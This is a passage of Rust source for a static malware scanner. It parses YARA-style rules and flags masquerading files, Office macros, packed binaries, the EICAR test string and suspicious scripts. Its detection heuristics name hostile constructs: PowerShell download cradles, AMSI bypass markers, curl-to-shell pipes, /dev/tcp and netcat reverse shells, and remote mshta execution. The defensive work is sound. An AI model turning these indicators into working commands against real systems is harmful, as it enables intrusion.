use anyhow::Result;
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;
use std::sync::{OnceLock, RwLock};

static GLOBAL_RULES: OnceLock<RwLock<Vec<StaticRule>>> = OnceLock::new();

fn rules_store() -> &'static RwLock<Vec<StaticRule>> {
    GLOBAL_RULES.get_or_init(|| RwLock::new(Vec::new()))
}

pub(crate) fn init_global_rules(path: &str) -> Result<usize> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return Ok(0);
    }
    let rules = load_static_rules(Path::new(trimmed))?;
    let count = rules.len();
    if let Ok(mut guard) = rules_store().write() {
        *guard = rules;
    }
    Ok(count)
}

pub(crate) fn inspect_file_with_global_rules(path: &Path) -> StaticAnalysis {
    let rules = rules_store()
        .read()
        .map(|g| g.clone())
        .unwrap_or_default();
    inspect_file(path, &rules)
}

/// Maximum bytes read from the beginning of a file for local static inspection.
pub(crate) const MAX_INSPECT_BYTES: usize = 512 * 1024;
/// Maximum bytes read from the end of a large file (e.g. ZIP Central Directory).
pub(crate) const TAIL_INSPECT_BYTES: usize = 64 * 1024;

/// Built-in EICAR standard anti-virus test string (split to avoid tripping host AV on source).
const EICAR_PART_A: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$";
const EICAR_PART_B: &[u8] = b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum CompiledStringPattern {
    Ascii(String),
    Wide { text: String, bytes: Vec<u8> },
    AsciiOrWide { text: String, wide_bytes: Vec<u8> },
    Bytes(Vec<u8>),
    Invalid,
}

impl CompiledStringPattern {
    fn matches(&self, head: &[u8], tail: &[u8]) -> bool {
        match self {
            CompiledStringPattern::Ascii(s) => {
                contains_ascii_case_insensitive(head, s) || contains_ascii_case_insensitive(tail, s)
            }
            CompiledStringPattern::Wide { text, bytes } => {
                contains_subslice(head, bytes)
                    || contains_subslice(tail, bytes)
                    || (text.is_ascii()
                        && (contains_utf16le_ascii_ci(head, text)
                            || contains_utf16le_ascii_ci(tail, text)))
            }
            CompiledStringPattern::AsciiOrWide { text, wide_bytes } => {
                contains_ascii_case_insensitive(head, text)
                    || contains_ascii_case_insensitive(tail, text)
                    || contains_subslice(head, wide_bytes)
                    || contains_subslice(tail, wide_bytes)
                    || (text.is_ascii()
                        && (contains_utf16le_ascii_ci(head, text)
                            || contains_utf16le_ascii_ci(tail, text)))
            }
            CompiledStringPattern::Bytes(bytes) => {
                contains_subslice(head, bytes) || contains_subslice(tail, bytes)
            }
            CompiledStringPattern::Invalid => false,
        }
    }
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub(crate) struct StaticRule {
    pub id: String,
    pub name: String,
    #[serde(default = "default_custom_rule_id")]
    pub rule_id: String,
    #[serde(default = "default_severity")]
    pub severity: String,
    #[serde(default)]
    pub mitre_id: String,
    #[serde(default)]
    pub extensions: Vec<String>,
    #[serde(default)]
    pub any_strings: Vec<String>,
    #[serde(default)]
    pub all_strings: Vec<String>,
    #[serde(default)]
    pub hex_patterns: Vec<String>,
    /// Optional YARA-style `N of them` threshold across `any_strings` + `hex_patterns`.
    #[serde(default)]
    pub min_matches: Option<usize>,
    /// Pre-decoded hex patterns populated at rule load time.
    #[serde(skip)]
    pub compiled_hex_patterns: Vec<Option<Vec<u8>>>,
    /// Pre-compiled per-identifier YARA patterns (prevents ASCII+wide double-counting).
    #[serde(skip)]
    pub compiled_yara_patterns: Vec<CompiledStringPattern>,
}

impl StaticRule {
    pub(crate) fn compile(&mut self) {
        self.compiled_hex_patterns = self
            .hex_patterns
            .iter()
            .map(|hp| decode_hex_pattern(hp))
            .collect();
    }
}

fn default_custom_rule_id() -> String {
    "100025".to_string()
}

fn default_severity() -> String {
    "high".to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub(crate) struct StaticFinding {
    pub rule_id: String,
    pub name: String,
    pub category: String,
    pub severity: String,
    pub mitre_id: String,
    pub detail: String,
    pub score: u32,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub(crate) struct StaticAnalysis {
    pub verdict: String,
    pub score: u32,
    pub file_magic: String,
    pub entropy: f64,
    pub top_rule_id: Option<String>,
    pub top_rule_level: Option<u32>,
    pub top_description: Option<String>,
    pub mitre_ids: Vec<String>,
    pub findings: Vec<StaticFinding>,
}

impl StaticAnalysis {
    pub(crate) fn clean(file_magic: String, entropy: f64) -> Self {
        Self {
            verdict: "clean".to_string(),
            score: 0,
            file_magic,
            entropy,
            top_rule_id: None,
            top_rule_level: None,
            top_description: None,
            mitre_ids: Vec::new(),
            findings: Vec::new(),
        }
    }

    pub(crate) fn is_clean(&self) -> bool {
        self.findings.is_empty()
    }
}

const MAX_RULE_DIR_DEPTH: usize = 8;

/// Load custom static rules from a JSON file, a YARA (`.yar`/`.yara`) file, or a directory
/// containing `.json`, `.yar`, and `.yara` rule files.
pub(crate) fn load_static_rules(path: &Path) -> Result<Vec<StaticRule>> {
    if path.is_dir() {
        let mut files = Vec::new();
        collect_rule_files(path, 0, &mut files)?;
        files.sort();
        let mut rules = Vec::new();
        for f in files {
            rules.extend(load_single_rule_file(&f)?);
        }
        return Ok(rules);
    }
    load_single_rule_file(path)
}

fn collect_rule_files(
    dir: &Path,
    depth: usize,
    out: &mut Vec<std::path::PathBuf>,
) -> Result<()> {
    if depth > MAX_RULE_DIR_DEPTH {
        return Ok(());
    }
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let p = entry.path();
        let Ok(meta) = std::fs::symlink_metadata(&p) else {
            continue;
        };
        if meta.file_type().is_symlink() {
            continue;
        }
        if meta.is_dir() {
            collect_rule_files(&p, depth + 1, out)?;
        } else if meta.is_file() {
            if let Some(ext) = p.extension().and_then(|e| e.to_str()) {
                if ext.eq_ignore_ascii_case("json")
                    || ext.eq_ignore_ascii_case("yar")
                    || ext.eq_ignore_ascii_case("yara")
                {
                    out.push(p);
                }
            }
        }
    }
    Ok(())
}

fn load_single_rule_file(path: &Path) -> Result<Vec<StaticRule>> {
    let raw = std::fs::read_to_string(path)?;
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(Vec::new());
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    if ext == "yar" || ext == "yara" || trimmed.starts_with("rule ") || trimmed.starts_with("/*") {
        return parse_yara_rules(&raw);
    }
    let val: serde_json::Value = serde_json::from_str(trimmed)?;
    if val.is_array() {
        let mut rules: Vec<StaticRule> = serde_json::from_value(val)?;
        for r in &mut rules {
            r.compile();
        }
        return Ok(rules);
    }
    if let Some(arr) = val.get("rules") {
        let mut rules: Vec<StaticRule> = serde_json::from_value(arr.clone())?;
        for r in &mut rules {
            r.compile();
        }
        return Ok(rules);
    }
    anyhow::bail!("static rules JSON must be an array or an object with a 'rules' array");
}

fn strip_yara_comments(src: &str) -> String {
    let mut out = String::with_capacity(src.len());
    let chars: Vec<char> = src.chars().collect();
    let mut i = 0;
    let mut in_str = false;
    while i < chars.len() {
        if in_str {
            out.push(chars[i]);
            if chars[i] == '\\' && i + 1 < chars.len() {
                i += 1;
                out.push(chars[i]);
            } else if chars[i] == '"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if chars[i] == '"' {
            in_str = true;
            out.push(chars[i]);
            i += 1;
        } else if chars[i] == '/' && i + 1 < chars.len() && chars[i + 1] == '/' {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
        } else if chars[i] == '/' && i + 1 < chars.len() && chars[i + 1] == '*' {
            i += 2;
            while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(chars.len());
        } else {
            out.push(chars[i]);
            i += 1;
        }
    }
    out
}

fn unescape_yara_string(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('n') => out.push('\n'),
                Some('r') => out.push('\r'),
                Some('t') => out.push('\t'),
                Some('"') => out.push('"'),
                Some('\\') => out.push('\\'),
                Some('x') => {
                    let h1 = chars.next().unwrap_or('0');
                    let h2 = chars.next().unwrap_or('0');
                    let hex_s = format!("{h1}{h2}");
                    if let Ok(b) = u8::from_str_radix(&hex_s, 16) {
                        out.push(b as char);
                    }
                }
                Some(other) => out.push(other),
                None => break,
            }
        } else {
            out.push(c);
        }
    }
    out
}

/// Pure-Rust subset parser for standard `.yar`/`.yara` rules (`meta`, `strings`, `condition`).
pub(crate) fn parse_yara_rules(src: &str) -> Result<Vec<StaticRule>> {
    let cleaned = strip_yara_comments(src);
    let mut rules = Vec::new();
    let bytes = cleaned.as_bytes();
    let mut pos = 0;

    while let Some(rel) = cleaned[pos..].find("rule ") {
        let start = pos + rel;
        // Ensure word boundary before `rule `
        if start > 0 && (bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_') {
            pos = start + 5;
            continue;
        }
        let after_rule = &cleaned[start + 5..];
        let Some(brace_rel) = after_rule.find('{') else {
            break;
        };
        let header = after_rule[..brace_rel].trim();
        let rule_name = header
            .split(|c: char| c.is_ascii_whitespace() || c == ':')
            .next()
            .unwrap_or("")
            .trim()
            .to_string();
        let body_start = start + 5 + brace_rel + 1;
        // Walk balanced braces, respecting quoted strings so `{` in hex patterns `{ 4D 5A }` works.
        let mut depth: i32 = 1;
        let mut in_str = false;
        let mut i = body_start;
        while i < bytes.len() && depth > 0 {
            let b = bytes[i];
            if in_str {
                if b == b'\\' {
                    i += 2;
                    continue;
                }
                if b == b'"' {
                    in_str = false;
                }
            } else {
                match b {
                    b'"' => in_str = true,
                    b'{' => depth += 1,
                    b'}' => depth -= 1,
                    _ => {}
                }
            }
            i += 1;
        }
        if depth != 0 {
            anyhow::bail!("unterminated YARA rule '{}'", rule_name);
        }
        let body = &cleaned[body_start..i - 1];
        pos = i;

        let mut description = rule_name.clone();
        let mut severity = "high".to_string();
        let mut mitre_id = String::new();
        let mut rule_id = "100025".to_string();
        let mut extensions: Vec<String> = Vec::new();
        let mut text_strings: Vec<String> = Vec::new();
        let mut hex_patterns: Vec<String> = Vec::new();
        let mut compiled_yara_patterns: Vec<CompiledStringPattern> = Vec::new();
        let mut condition_lines: Vec<String> = Vec::new();

        #[derive(PartialEq, Eq)]
        enum YaraSection {
            None,
            Meta,
            Strings,
            Condition,
        }
        let mut sec = YaraSection::None;

        for line in body.lines() {
            let t = line.trim();
            if t.is_empty() {
                continue;
            }
            if t == "meta:" {
                sec = YaraSection::Meta;
                continue;
            } else if t == "strings:" {
                sec = YaraSection::Strings;
                continue;
            } else if t == "condition:" {
                sec = YaraSection::Condition;
                continue;
            }

            match sec {
                YaraSection::Meta => {
                    if let Some((k, v)) = t.split_once('=') {
                        let key = k.trim().to_ascii_lowercase();
                        let val = v.trim().trim_matches('"').to_string();
                        match key.as_str() {
                            "description" => description = val,
                            "severity" => severity = val,
                            "mitre_id" | "mitre" | "mitre_attack" => mitre_id = val,
                            "rule_id" => rule_id = val,
                            "extensions" => {
                                extensions = val
                                    .split(',')
                                    .map(|e| e.trim().to_string())
                                    .filter(|e| !e.is_empty())
                                    .collect();
                            }
                            _ => {}
                        }
                    }
                }
                YaraSection::Strings => {
                    if let Some((_, rhs)) = t.split_once('=') {
                        let rhs = rhs.trim();
                        if rhs.starts_with('"') {
                            // Find closing unescaped quote
                            let rbytes = rhs.as_bytes();
                            let mut j = 1;
                            while j < rbytes.len() {
                                if rbytes[j] == b'\\' {
                                    j += 2;
                                    continue;
                                }
                                if rbytes[j] == b'"' {
                                    break;
                                }
                                j += 1;
                            }
                            let lit = unescape_yara_string(&rhs[1..j.min(rhs.len())]);
                            let mods = rhs.get(j + 1..).unwrap_or("").to_ascii_lowercase();
                            if !lit.is_empty() {
                                let has_wide = mods.split_whitespace().any(|m| m == "wide");
                                let has_ascii = mods.split_whitespace().any(|m| m == "ascii");
                                text_strings.push(lit.clone());
                                if has_wide && has_ascii {
                                    let wide_bytes: Vec<u8> = lit
                                        .encode_utf16()
                                        .flat_map(|u| u.to_le_bytes())
                                        .collect();
                                    compiled_yara_patterns.push(
                                        CompiledStringPattern::AsciiOrWide {
                                            text: lit,
                                            wide_bytes,
                                        },
                                    );
                                } else if has_wide {
                                    let wide_bytes: Vec<u8> = lit
                                        .encode_utf16()
                                        .flat_map(|u| u.to_le_bytes())
                                        .collect();
                                    compiled_yara_patterns.push(CompiledStringPattern::Wide {
                                        text: lit,
                                        bytes: wide_bytes,
                                    });
                                } else {
                                    compiled_yara_patterns.push(CompiledStringPattern::Ascii(lit));
                                }
                            }
                        } else if rhs.starts_with('{') {
                            if let Some(end_brace) = rhs.find('}') {
                                let hex_body = rhs[1..end_brace].trim().to_string();
                                if !hex_body.is_empty() {
                                    let pat = match decode_hex_pattern(&hex_body) {
                                        Some(bytes) => CompiledStringPattern::Bytes(bytes),
                                        None => CompiledStringPattern::Invalid,
                                    };
                                    compiled_yara_patterns.push(pat);
                                    hex_patterns.push(hex_body);
                                }
                            }
                        }
                    }
                }
                YaraSection::Condition => condition_lines.push(t.to_string()),
                YaraSection::None => {}
            }
        }

        if rule_name.is_empty() || compiled_yara_patterns.is_empty() {
            continue;
        }
        let cond = condition_lines.join(" ").to_ascii_lowercase();
        let total_patterns = compiled_yara_patterns.len();
        let (all_strings, any_strings, min_matches) = if cond.contains("all of")
            || (cond.contains(" and ") && !cond.contains(" or "))
        {
            (text_strings, Vec::new(), None)
        } else if let Some(n) = parse_yara_n_of(&cond) {
            (Vec::new(), text_strings, Some(n.clamp(1, total_patterns)))
        } else {
            (Vec::new(), text_strings, Some(1))
        };

        let mut rule = StaticRule {
            id: rule_name,
            name: description,
            rule_id,
            severity,
            mitre_id,
            extensions,
            any_strings,
            all_strings,
            hex_patterns,
            min_matches,
            compiled_hex_patterns: Vec::new(),
            compiled_yara_patterns,
        };
        rule.compile();
        rules.push(rule);
    }
    Ok(rules)
}

fn parse_yara_n_of(cond: &str) -> Option<usize> {
    let tokens: Vec<&str> = cond.split_whitespace().collect();
    for w in tokens.windows(2) {
        if w[1] == "of" {
            if let Ok(n) = w[0].parse::<usize>() {
                return Some(n);
            }
        }
    }
    None
}

fn read_bounded_slices(path: &Path) -> Result<(Vec<u8>, Vec<u8>, u64)> {
    let mut file = File::open(path)?;
    let total_len = file.metadata()?.len();

    let head_len = (total_len as usize).min(MAX_INSPECT_BYTES);
    let mut head = vec![0u8; head_len];
    if head_len > 0 {
        file.read_exact(&mut head)?;
    }

    let mut tail = Vec::new();
    if total_len as usize > MAX_INSPECT_BYTES {
        let tail_len = (total_len as usize).min(TAIL_INSPECT_BYTES);
        let seek_pos = total_len.saturating_sub(tail_len as u64);
        if file.seek(SeekFrom::Start(seek_pos)).is_ok() {
            tail.resize(tail_len, 0);
            if file.read_exact(&mut tail).is_err() {
                tail.clear();
            }
        }
    }

    Ok((head, tail, total_len))
}

pub(crate) fn detect_magic(buf: &[u8]) -> &'static str {
    if buf.len() >= 2 && &buf[..2] == b"MZ" {
        if buf.len() >= 64 {
            let pe_off = u32::from_le_bytes([buf[60], buf[61], buf[62], buf[63]]) as usize;
            if pe_off + 4 <= buf.len() && &buf[pe_off..pe_off + 4] == b"PE\0\0" {
                return "pe";
            }
        }
        return "pe_dos";
    }
    if buf.len() >= 4 && &buf[..4] == b"\x7fELF" {
        return "elf";
    }
    if buf.len() >= 4
        && matches!(
            &buf[..4],
            b"\xFE\xED\xFA\xCE"
                | b"\xFE\xED\xFA\xCF"
                | b"\xCE\xFA\xED\xFE"
                | b"\xCF\xFA\xED\xFE"
                | b"\xCA\xFE\xBA\xBE"
        )
    {
        return "macho";
    }
    if buf.len() >= 4 && &buf[..4] == b"PK\x03\x04" {
        return "zip";
    }
    if buf.len() >= 8 && &buf[..8] == b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" {
        return "ole2";
    }
    if buf.len() >= 5 && &buf[..5] == b"%PDF-" {
        return "pdf";
    }
    if buf.len() >= 2 && &buf[..2] == b"#!" {
        return "script_shebang";
    }
    "unknown"
}

pub(crate) fn shannon_entropy(buf: &[u8]) -> f64 {
    if buf.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in buf {
        counts[b as usize] += 1;
    }
    let len = buf.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    (ent * 1000.0).round() / 1000.0
}

fn contains_subslice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() || needle.len() > haystack.len() {
        return false;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

fn contains_ascii_case_insensitive(haystack: &[u8], needle: &str) -> bool {
    let nb = needle.as_bytes();
    if nb.is_empty() || nb.len() > haystack.len() {
        return false;
    }
    haystack
        .windows(nb.len())
        .any(|w| w.eq_ignore_ascii_case(nb))
}

fn contains_utf16le_ascii_ci(haystack: &[u8], needle: &str) -> bool {
    let nb = needle.as_bytes();
    let needed = nb.len() * 2;
    if nb.is_empty() || needed > haystack.len() {
        return false;
    }
    haystack.windows(needed).any(|w| {
        nb.iter().enumerate().all(|(i, &c)| {
            w[i * 2].eq_ignore_ascii_case(&c) && w[i * 2 + 1] == 0
        })
    })
}

fn decode_hex_pattern(pattern: &str) -> Option<Vec<u8>> {
    let clean: String = pattern.chars().filter(|c| !c.is_whitespace()).collect();
    if clean.is_empty() || clean.len() % 2 != 0 {
        return None;
    }
    hex::decode(clean).ok()
}

/// Extract member filenames from ZIP Local File Headers (`PK\x03\x04`) and
/// Central Directory Headers (`PK\x01\x02`) without decompressing any payload.
pub(crate) fn extract_zip_member_names(head: &[u8], tail: &[u8]) -> Vec<String> {
    let mut names = BTreeSet::new();

    // Parse Local File Headers in head
    let mut i = 0;
    while i + 30 <= head.len() {
        if &head[i..i + 4] == b"PK\x03\x04" {
            let name_len = u16::from_le_bytes([head[i + 26], head[i + 27]]) as usize;
            let extra_len = u16::from_le_bytes([head[i + 28], head[i + 29]]) as usize;
            let name_start = i + 30;
            let name_end = name_start + name_len;
            if name_len > 0 && name_len <= 512 && name_end <= head.len() {
                if let Ok(name) = std::str::from_utf8(&head[name_start..name_end]) {
                    names.insert(name.to_string());
                }
                i = (name_end + extra_len).min(head.len());
                continue;
            }
        }
        i += 1;
    }

    // Parse Central Directory Headers in head and tail
    for slice in [head, tail] {
        let mut j = 0;
        while j + 46 <= slice.len() {
            if &slice[j..j + 4] == b"PK\x01\x02" {
                let name_len = u16::from_le_bytes([slice[j + 28], slice[j + 29]]) as usize;
                let extra_len = u16::from_le_bytes([slice[j + 30], slice[j + 31]]) as usize;
                let comment_len = u16::from_le_bytes([slice[j + 32], slice[j + 33]]) as usize;
                let name_start = j + 46;
                let name_end = name_start + name_len;
                if name_len > 0 && name_len <= 512 && name_end <= slice.len() {
                    if let Ok(name) = std::str::from_utf8(&slice[name_start..name_end]) {
                        names.insert(name.to_string());
                    }
                    j = (name_end + extra_len + comment_len).min(slice.len());
                    continue;
                }
            }
            j += 1;
        }
    }

    names.into_iter().collect()
}

fn extension_lower(path: &Path) -> String {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|e| format!(".{}", e.to_ascii_lowercase()))
        .unwrap_or_default()
}

fn severity_to_score(sev: &str) -> u32 {
    match sev.to_ascii_lowercase().as_str() {
        "critical" => 95,
        "high" => 75,
        "medium" => 45,
        "low" => 25,
        _ => 50,
    }
}

fn severity_to_rule_level(sev: &str) -> u32 {
    match sev.to_ascii_lowercase().as_str() {
        "critical" => 12,
        "high" => 10,
        "medium" => 7,
        _ => 6,
    }
}

/// Inspect a file locally using built-in static heuristics plus optional custom rules.
pub(crate) fn inspect_file(path: &Path, custom_rules: &[StaticRule]) -> StaticAnalysis {
    let (head, tail, total_len) = match read_bounded_slices(path) {
        Ok(v) => v,
        Err(_) => return StaticAnalysis::clean("unreadable".to_string(), 0.0),
    };
    inspect_bytes(path, &head, &tail, total_len, custom_rules)
}

pub(crate) fn inspect_bytes(
    path: &Path,
    head: &[u8],
    tail: &[u8],
    total_len: u64,
    custom_rules: &[StaticRule],
) -> StaticAnalysis {
    let magic = detect_magic(head);
    let entropy = shannon_entropy(head);
    let ext = extension_lower(path);
    let mut findings: Vec<StaticFinding> = Vec::new();

    // 1. Built-in EICAR test signature (Rule 100020)
    let mut eicar_sig = Vec::with_capacity(EICAR_PART_A.len() + EICAR_PART_B.len());
    eicar_sig.extend_from_slice(EICAR_PART_A);
    eicar_sig.extend_from_slice(EICAR_PART_B);
    if contains_subslice(head, &eicar_sig) || contains_subslice(tail, &eicar_sig) {
        findings.push(StaticFinding {
            rule_id: "100020".to_string(),
            name: "eicar_test_signature".to_string(),
            category: "signature".to_string(),
            severity: "critical".to_string(),
            mitre_id: "T1204.002".to_string(),
            detail: "Standard EICAR anti-virus test signature matched locally".to_string(),
            score: 100,
        });
    }

    // 2. Magic-byte vs extension masquerading (Rule 100021, T1036.007)
    const PASSIVE_DOC_OR_MEDIA_EXTS: &[&str] = &[
        ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
        ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".ico",
        ".mp3", ".mp4", ".wav", ".avi", ".mov", ".txt", ".csv", ".rtf",
    ];
    let is_executable_magic = matches!(magic, "pe" | "pe_dos" | "elf" | "macho" | "script_shebang");
    if is_executable_magic && PASSIVE_DOC_OR_MEDIA_EXTS.contains(&ext.as_str()) {
        findings.push(StaticFinding {
            rule_id: "100021".to_string(),
            name: "magic_extension_masquerading".to_string(),
            category: "masquerading".to_string(),
            severity: "high".to_string(),
            mitre_id: "T1036.007".to_string(),
            detail: format!("File claims extension '{}' but header magic is '{}'", ext, magic),
            score: 80,
        });
    }

    // 3. Archive / Office macro & weaponized container inspection (Rule 100022)
    if magic == "zip" {
        let members = extract_zip_member_names(head, tail);
        let mut macro_hits = Vec::new();
        let mut dangerous_members = Vec::new();

        const DANGEROUS_INNER_EXTS: &[&str] = &[
            ".exe", ".dll", ".scr", ".pif", ".bat", ".cmd", ".ps1", ".psm1",
            ".vbs", ".vbe", ".js", ".jse", ".hta", ".wsf", ".wsh", ".lnk",
            ".msi", ".cpl", ".iso", ".img",
        ];

        for m in &members {
            let ml = m.to_ascii_lowercase().replace('\\', "/");
            if ml.ends_with("vbaproject.bin")
                || ml.ends_with("vbadata.xml")
                || ml.contains("/macros/")
                || ml.starts_with("macros/")
            {
                macro_hits.push(m.clone());
            } else if DANGEROUS_INNER_EXTS.iter().any(|e| ml.ends_with(e)) {
                dangerous_members.push(m.clone());
            }
        }

        if !macro_hits.is_empty() {
            findings.push(StaticFinding {
                rule_id: "100022".to_string(),
                name: "ooxml_vba_macro".to_string(),
                category: "macro".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1566.001".to_string(),
                detail: format!("Office ZIP container includes VBA macro stream: {}", macro_hits.join(", ")),
                score: 70,
            });
        }
        if !dangerous_members.is_empty() {
            let sample: Vec<String> = dangerous_members.into_iter().take(5).collect();
            findings.push(StaticFinding {
                rule_id: "100022".to_string(),
                name: "weaponized_archive_member".to_string(),
                category: "archive".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1204.002".to_string(),
                detail: format!("Archive contains executable/script payload(s): {}", sample.join(", ")),
                score: 75,
            });
        }
    } else if magic == "ole2" {
        let has_vba = contains_ascii_case_insensitive(head, "_vba_project")
            || contains_utf16le_ascii_ci(head, "_vba_project")
            || contains_utf16le_ascii_ci(head, "vba");
        let has_auto = [
            "autoopen",
            "autoexec",
            "document_open",
            "workbook_open",
            "auto_open",
        ]
        .iter()
        .any(|m| contains_ascii_case_insensitive(head, m) || contains_utf16le_ascii_ci(head, m));
        if has_vba && has_auto {
            findings.push(StaticFinding {
                rule_id: "100022".to_string(),
                name: "ole2_autoexec_vba_macro".to_string(),
                category: "macro".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1566.001".to_string(),
                detail: "Legacy OLE2 Office document contains VBA macro with AutoOpen/AutoExec trigger".to_string(),
                score: 75,
            });
        }
    }

    // 4. High-signal malicious script patterns (Rule 100023)
    const SCRIPT_EXTS: &[&str] = &[
        ".ps1", ".psm1", ".bat", ".cmd", ".sh", ".bash",
        ".vbs", ".vbe", ".js", ".jse", ".hta", ".wsf", ".py",
    ];
    let is_script = magic == "script_shebang" || SCRIPT_EXTS.contains(&ext.as_str());
    if is_script {
        let lower_text = String::from_utf8_lossy(head).to_ascii_lowercase();

        // PowerShell download cradle / encoded execution / AMSI bypass
        let ps_encoded = lower_text.contains("-encodedcommand")
            || lower_text.contains(" -enc ")
            || lower_text.contains("frombase64string");
        let ps_exec = lower_text.contains("invoke-expression")
            || lower_text.contains("iex(")
            || lower_text.contains("iex ")
            || lower_text.contains("downloadstring")
            || lower_text.contains("net.webclient")
            || lower_text.contains("-windowstyle hidden")
            || lower_text.contains("-w hidden");
        let ps_amsi = lower_text.contains("amsiutils") || lower_text.contains("amsiinitfailed");
        if ps_amsi || (ps_encoded && ps_exec) {
            findings.push(StaticFinding {
                rule_id: "100023".to_string(),
                name: "suspicious_powershell_script".to_string(),
                category: "script".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1059.001".to_string(),
                detail: if ps_amsi {
                    "PowerShell script contains AMSI bypass indicator".to_string()
                } else {
                    "PowerShell script combines encoded payload with download/IEX execution".to_string()
                },
                score: 75,
            });
        }

        // Shell download-and-execute or reverse shell
        let sh_pipe = (lower_text.contains("curl ") || lower_text.contains("wget "))
            && (lower_text.contains("| sh")
                || lower_text.contains("| bash")
                || lower_text.contains("| /bin/sh")
                || lower_text.contains("| /bin/bash"));
        let sh_revshell = lower_text.contains("/dev/tcp/")
            || ((lower_text.contains("nc ") || lower_text.contains("ncat "))
                && lower_text.contains(" -e /bin/"));
        if sh_pipe || sh_revshell {
            findings.push(StaticFinding {
                rule_id: "100023".to_string(),
                name: "suspicious_shell_script".to_string(),
                category: "script".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1059.004".to_string(),
                detail: if sh_revshell {
                    "Shell script contains interactive reverse-shell construct".to_string()
                } else {
                    "Shell script pipes remote download directly into shell interpreter".to_string()
                },
                score: 75,
            });
        }

        // VBS / JS / HTA dropper indicators
        let wsh = lower_text.contains("wscript.shell") || lower_text.contains("activexobject");
        let wsh_payload = lower_text.contains("xmlhttp")
            || lower_text.contains("adodb.stream")
            || lower_text.contains("powershell")
            || lower_text.contains("cmd.exe");
        let mshta_remote = lower_text.contains("mshta http://") || lower_text.contains("mshta https://");
        if mshta_remote || (wsh && wsh_payload) {
            findings.push(StaticFinding {
                rule_id: "100023".to_string(),
                name: "suspicious_script_dropper".to_string(),
                category: "script".to_string(),
                severity: "high".to_string(),
                mitre_id: "T1059.005".to_string(),
                detail: "Script combines WScript/ActiveX host with download or command execution".to_string(),
                score: 70,
            });
        }
    }

    // 5. High-entropy packed executable advisory (Rule 100024, T1027.002)
    if matches!(magic, "pe" | "elf" | "macho") && total_len >= 4096 && entropy >= 7.2 {
        findings.push(StaticFinding {
            rule_id: "100024".to_string(),
            name: "high_entropy_packed_binary".to_string(),
            category: "packing".to_string(),
            severity: "medium".to_string(),
            mitre_id: "T1027.002".to_string(),
            detail: format!("Executable ({}) exhibits high Shannon entropy ({:.2} bits/byte)", magic, entropy),
            score: 30,
        });
    }

    // 6. External custom static rules (--static-rules)
    for rule in custom_rules {
        if !rule.extensions.is_empty()
            && !rule
                .extensions
                .iter()
                .any(|e| e.eq_ignore_ascii_case(&ext))
        {
            continue;
        }
        let has_conditions = !rule.compiled_yara_patterns.is_empty()
            || !rule.any_strings.is_empty()
            || !rule.all_strings.is_empty()
            || !rule.hex_patterns.is_empty();
        if !has_conditions {
            continue;
        }
        if !rule.compiled_yara_patterns.is_empty() {
            if let Some(min_n) = rule.min_matches {
                let hits = rule
                    .compiled_yara_patterns
                    .iter()
                    .filter(|pat| pat.matches(head, tail))
                    .count();
                if hits < min_n {
                    continue;
                }
            } else if !rule
                .compiled_yara_patterns
                .iter()
                .all(|pat| pat.matches(head, tail))
            {
                continue;
            }
        } else if let Some(min_n) = rule.min_matches {
            let str_hits = rule
                .any_strings
                .iter()
                .filter(|s| {
                    contains_ascii_case_insensitive(head, s)
                        || contains_ascii_case_insensitive(tail, s)
                })
                .count();
            let hex_hits = if rule.compiled_hex_patterns.len() == rule.hex_patterns.len() {
                rule.compiled_hex_patterns
                    .iter()
                    .filter(|opt| {
                        opt.as_deref()
                            .map(|bytes| {
                                contains_subslice(head, bytes) || contains_subslice(tail, bytes)
                            })
                            .unwrap_or(false)
                    })
                    .count()
            } else {
                rule.hex_patterns
                    .iter()
                    .filter(|hp| {
                        decode_hex_pattern(hp)
                            .map(|bytes| {
                                contains_subslice(head, &bytes) || contains_subslice(tail, &bytes)
                            })
                            .unwrap_or(false)
                    })
                    .count()
            };
            if str_hits + hex_hits < min_n {
                continue;
            }
        } else {
            let all_ok = rule.all_strings.iter().all(|s| {
                contains_ascii_case_insensitive(head, s)
                    || contains_ascii_case_insensitive(tail, s)
            });
            if !all_ok {
                continue;
            }
            let any_ok = rule.any_strings.is_empty()
                || rule.any_strings.iter().any(|s| {
                    contains_ascii_case_insensitive(head, s)
                        || contains_ascii_case_insensitive(tail, s)
                });
            if !any_ok {
                continue;
            }
            let hex_ok = if rule.compiled_hex_patterns.len() == rule.hex_patterns.len() {
                rule.compiled_hex_patterns.iter().all(|opt| {
                    opt.as_deref()
                        .map(|bytes| {
                            contains_subslice(head, bytes) || contains_subslice(tail, bytes)
                        })
